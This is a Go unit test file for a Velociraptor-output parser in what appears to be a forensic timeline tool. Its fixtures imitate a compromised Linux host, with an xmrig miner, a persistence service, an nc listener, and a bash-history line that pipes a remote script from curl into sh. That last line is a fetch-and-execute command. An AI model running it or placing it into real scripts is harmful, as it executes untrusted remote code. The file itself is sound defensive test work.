package velociraptor

import (
	"context"
	"os"
	"path/filepath"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	for _, path := range []string{
		"results/All Linux.Sys.Pslist.json",
		"results/All Generic.System.Pstree.json",
		"results/All Linux.Network.Netstat.json",
		"results/All Linux.Sys.Services.json",
		"results/All Linux.Applications.Docker.Info.json",
		"results/All Linux.Sys.BashHistory.json",
		"results/All Windows.System.Pslist.json",
	} {
		if !p.Detect(path) {
			t.Errorf("Detect(%q) = false, want true", path)
		}
	}
	for _, no := range []string{
		"metadata.json",
		"package.json",
		"config.v2.json",
		"volatility.json",
		"notes.txt",
	} {
		if p.Detect(no) {
			t.Errorf("Detect(%q) = true, want false", no)
		}
	}

	valid := []string{
		`{"ClientId":"C.1234","Fqdn":"web01.local","FlowId":"F.1","Pid":42,"CommandLine":"/bin/sh"}`,
		`{"Fqdn":"web01.local","LocalAddr":"10.0.0.5:443","RemoteAddr":"203.0.113.9:51234","Status":"ESTABLISHED"}`,
		`{"FlowId":"F.2","Unit":"ssh.service","Active":"active","Sub":"running"}`,
		`{"ClientId":"C.1234","ServerVersion":"24.0.7","Containers":3}`,
	}
	for _, s := range valid {
		if !p.ConfirmContent([]byte(s)) {
			t.Errorf("ConfirmContent(%q) = false, want true", s)
		}
	}

	invalid := []string{
		"",
		`{"name":"myapp","version":"1.0.0"}`,
		`[{"ClientId":"C.1","Pid":1}]`,
		`not json at all`,
		`{"ClientId":"C.1","UnrelatedKey":"val"}`,
	}
	for _, s := range invalid {
		if p.ConfirmContent([]byte(s)) {
			t.Errorf("ConfirmContent(%q) = true, want false", s)
		}
	}
}

func TestParse_AllSupportedSchemasAndEmptyFile(t *testing.T) {
	dir := t.TempDir()
	p := New()

	// 0. Empty 0-byte .json file must succeed cleanly with 0 events.
	emptyPath := filepath.Join(dir, "All Linux.Sys.Empty.json")
	if err := os.WriteFile(emptyPath, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	emptyRes, err := p.Parse(emptyPath)
	if err != nil || len(emptyRes.Events) != 0 {
		t.Fatalf("empty file: events=%d err=%v, want 0/nil", len(emptyRes.Events), err)
	}

	// 1. Pslist
	psBody := `{"ClientId":"C.abc123","FlowId":"F.100","Fqdn":"linux-web01","Pid":1337,"Ppid":1,"Name":"xmrig","CommandLine":["/tmp/.h/xmrig","--donate-level=1"],"Exe":"/tmp/.h/xmrig (deleted)","Username":"www-data","CreatedTime":"2026-01-15T10:00:00Z","Hash":{"SHA256":"deadbeef","MD5":"cafebabe"}}` + "\n"
	psPath := filepath.Join(dir, "All Linux.Sys.Pslist.json")
	if err := os.WriteFile(psPath, []byte(psBody), 0o600); err != nil {
		t.Fatal(err)
	}
	psRes, err := p.ParseWithContext(psPath, parsers.ParseContext{EvidencePath: "results/All Linux.Sys.Pslist.json"})
	if err != nil || len(psRes.Events) != 1 {
		t.Fatalf("pslist: events=%d err=%v", len(psRes.Events), err)
	}
	ev := psRes.Events[0]
	if ev.EventType != model.EventProcessCreate || ev.ArtifactType != model.ArtifactVelociraptor {
		t.Errorf("pslist type/artifact = %q/%q", ev.EventType, ev.ArtifactType)
	}
	if ev.PID != 1337 || ev.PPID != 1 || ev.ProcessName != "xmrig" || ev.User != "www-data" || ev.Host != "linux-web01" {
		t.Errorf("pslist fields unexpected: %+v", ev)
	}
	if ev.CommandLine != "/tmp/.h/xmrig --donate-level=1" || ev.FilePath != "/tmp/.h/xmrig (deleted)" {
		t.Errorf("pslist cmd/exe unexpected: cmd=%q exe=%q", ev.CommandLine, ev.FilePath)
	}
	if ev.Extra["sha256"] != "deadbeef" || ev.Extra["md5"] != "cafebabe" || ev.Extra["deleted"] != "true" ||
		ev.Extra["velociraptor_client_id"] != "C.abc123" || ev.Extra["velociraptor_flow_id"] != "F.100" {
		t.Errorf("pslist extra unexpected: %+v", ev.Extra)
	}
	if !ev.Timestamp.Equal(time.Date(2026, 1, 15, 10, 0, 0, 0, time.UTC)) {
		t.Errorf("pslist ts = %v", ev.Timestamp)
	}

	// 2. Netstat (nested Laddr/Raddr + flat LocalAddr/RemoteAddr)
	netBody := `{"ClientId":"C.abc123","FlowId":"F.101","Fqdn":"linux-web01","Pid":1337,"Name":"xmrig","CommandLine":"/tmp/.h/xmrig","Laddr":{"IP":"10.0.0.5","Port":44100},"Raddr":{"IP":"203.0.113.50","Port":3333},"Status":"ESTABLISHED","Type":"TCP"}` + "\n" +
		`{"ClientId":"C.win01","FlowId":"F.102","Fqdn":"win-app01","Pid":888,"Name":"powershell.exe","LocalAddr":"10.0.0.9:51234","RemoteAddr":"198.51.100.7:443","State":"ESTABLISHED"}` + "\n"
	netPath := filepath.Join(dir, "All Linux.Network.Netstat.json")
	if err := os.WriteFile(netPath, []byte(netBody), 0o600); err != nil {
		t.Fatal(err)
	}
	netRes, err := p.Parse(netPath)
	if err != nil || len(netRes.Events) != 2 {
		t.Fatalf("netstat: events=%d err=%v", len(netRes.Events), err)
	}
	n0 := netRes.Events[0]
	if n0.EventType != model.EventNetworkConnection || n0.NetworkSource != "10.0.0.5" || n0.NetworkDest != "203.0.113.50" || n0.NetworkDestPort != 3333 || n0.Extra["state"] != "ESTABLISHED" {
		t.Errorf("netstat[0] unexpected: %+v", n0)
	}
	n1 := netRes.Events[1]
	if n1.NetworkSource != "10.0.0.9" || n1.NetworkDest != "198.51.100.7" || n1.NetworkDestPort != 443 || n1.Host != "win-app01" {
		t.Errorf("netstat[1] unexpected: %+v", n1)
	}

	// 3. Services
	svcBody := `{"ClientId":"C.abc123","FlowId":"F.103","Fqdn":"linux-web01","Unit":"persist.service","Load":"loaded","Active":"active","Sub":"running","Description":"Suspicious background service"}` + "\n"
	svcPath := filepath.Join(dir, "All Linux.Sys.Services.json")
	if err := os.WriteFile(svcPath, []byte(svcBody), 0o600); err != nil {
		t.Fatal(err)
	}
	svcRes, err := p.Parse(svcPath)
	if err != nil || len(svcRes.Events) != 1 {
		t.Fatalf("services: events=%d err=%v", len(svcRes.Events), err)
	}
	s0 := svcRes.Events[0]
	if s0.EventType != model.EventServiceMessage || s0.Extra["unit"] != "persist.service" || s0.Extra["active"] != "active" || s0.Extra["sub"] != "running" {
		t.Errorf("services[0] unexpected: %+v", s0)
	}

	// 4. BashHistory
	histBody := `{"ClientId":"C.abc123","FlowId":"F.104","Fqdn":"linux-web01","User":"root","OSPath":"/root/.bash_history","Command":"curl -s http://203.0.113.50/s.sh | sh"}` + "\n"
	histPath := filepath.Join(dir, "All Linux.Sys.BashHistory.json")
	if err := os.WriteFile(histPath, []byte(histBody), 0o600); err != nil {
		t.Fatal(err)
	}
	histRes, err := p.Parse(histPath)
	if err != nil || len(histRes.Events) != 1 {
		t.Fatalf("bashhistory: events=%d err=%v", len(histRes.Events), err)
	}
	h0 := histRes.Events[0]
	if h0.EventType != model.EventBashHistoryCommand || h0.User != "root" || h0.CommandLine != "curl -s http://203.0.113.50/s.sh | sh" {
		t.Errorf("bashhistory[0] unexpected: %+v", h0)
	}

	// 5. Docker.Info
	docBody := `{"ClientId":"C.abc123","FlowId":"F.105","Fqdn":"linux-web01","ServerVersion":"24.0.7","Containers":4,"ContainersRunning":2,"KernelVersion":"6.1.0-18-amd64"}` + "\n"
	docPath := filepath.Join(dir, "All Linux.Applications.Docker.Info.json")
	if err := os.WriteFile(docPath, []byte(docBody), 0o600); err != nil {
		t.Fatal(err)
	}
	docRes, err := p.Parse(docPath)
	if err != nil || len(docRes.Events) != 1 {
		t.Fatalf("docker.info: events=%d err=%v", len(docRes.Events), err)
	}
	d0 := docRes.Events[0]
	if d0.EventType != model.EventServiceMessage || d0.Extra["server_version"] != "24.0.7" || d0.Extra["containers_running"] != "2" {
		t.Errorf("docker[0] unexpected: %+v", d0)
	}
}

func TestParseStreamCountsUndatedCoverage(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "All Linux.Network.Netstat.json")
	content := "{\"FlowId\":\"F.TEST\",\"ClientId\":\"C.1\",\"Fqdn\":\"srv01\",\"Pid\":42,\"Name\":\"nc\",\"Laddr\":\"10.0.0.2\",\"Lport\":4444,\"Raddr\":\"198.51.100.7\",\"Rport\":80,\"Status\":\"ESTABLISHED\"}\n" +
		"{\"FlowId\":\"F.TEST\",\"ClientId\":\"C.1\",\"Fqdn\":\"srv01\",\"Pid\":99,\"Name\":\"sshd\",\"Laddr\":\"0.0.0.0\",\"Lport\":22,\"Status\":\"LISTEN\"}\n"
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}

	var emitted, undated int
	cov, err := New().ParseStream(context.Background(), path, parsers.ParseContext{EvidencePath: path}, func(batch parsers.ParseResult) error {
		for _, ev := range batch.Events {
			emitted++
			if ev.Timestamp.IsZero() {
				undated++
			}
		}
		return nil
	})
	if err != nil {
		t.Fatalf("ParseStream: %v", err)
	}
	if emitted != 2 || undated != 2 {
		t.Fatalf("emitted=%d undated=%d, want 2/2", emitted, undated)
	}
	if cov == nil || cov.RecordsRead != 2 || cov.Mapped != 2 || cov.Undated != 2 {
		t.Fatalf("coverage = %+v, want RecordsRead=2 Mapped=2 Undated=2", cov)
	}
}
